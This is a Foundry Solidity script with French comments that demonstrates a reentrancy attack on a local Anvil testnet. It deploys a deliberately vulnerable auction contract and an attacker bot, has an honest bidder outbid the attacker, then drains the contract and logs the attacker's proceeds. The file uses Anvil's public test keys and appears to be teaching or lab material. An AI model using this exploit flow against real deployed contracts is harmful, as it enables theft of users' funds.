// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Script, console} from "forge-std/Script.sol";
import {AdminAuction} from "../../src/auction/vulnerable/AdminAuction.sol";
import {ReentrancyAttacker, IAdminAuction} from "../../src/attackers/ReentrancyAttacker.sol";

/// Demo live sur Anvil : forge script script/attacks/ReentrancyAttack.s.sol --rpc-url http://127.0.0.1:8545 --broadcast
contract ReentrancyAttackScript is Script {
    // Cles de test Anvil (publiques, fonds fictifs - JAMAIS sur un vrai reseau)
    uint256 constant SELLER_PK = 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80;
    uint256 constant HONEST_PK = 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d;
    uint256 constant ATTACKER_PK = 0x5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a;

    function run() external {
        // 1. Le vendeur deploie l'enchere et la cree
        vm.startBroadcast(SELLER_PK);
        AdminAuction auction = new AdminAuction();
        uint256 id = auction.createAuction("Tableau", 0, 1 days);
        vm.stopBroadcast();

        // 2. L'attaquant deploie son bot et mise 1 ETH
        vm.startBroadcast(ATTACKER_PK);
        ReentrancyAttacker bot = new ReentrancyAttacker(IAdminAuction(address(auction)));
        bot.placeBid{value: 1 ether}(id);
        vm.stopBroadcast();

        // 3. Un encherisseur honnete surenchérit a 2 ETH (credite l'attaquant de 1 ETH)
        vm.startBroadcast(HONEST_PK);
        auction.bid{value: 2 ether}(id);
        vm.stopBroadcast();

        console.log("Solde du contrat avant attaque (wei) :", address(auction).balance);

        // 4. L'attaquant vide le contrat
        vm.startBroadcast(ATTACKER_PK);
        bot.attack();
        vm.stopBroadcast();

        console.log("Solde du contrat apres attaque (wei) :", address(auction).balance);
        console.log("Butin de l'attaquant (wei)          :", address(bot).balance);
    }
}
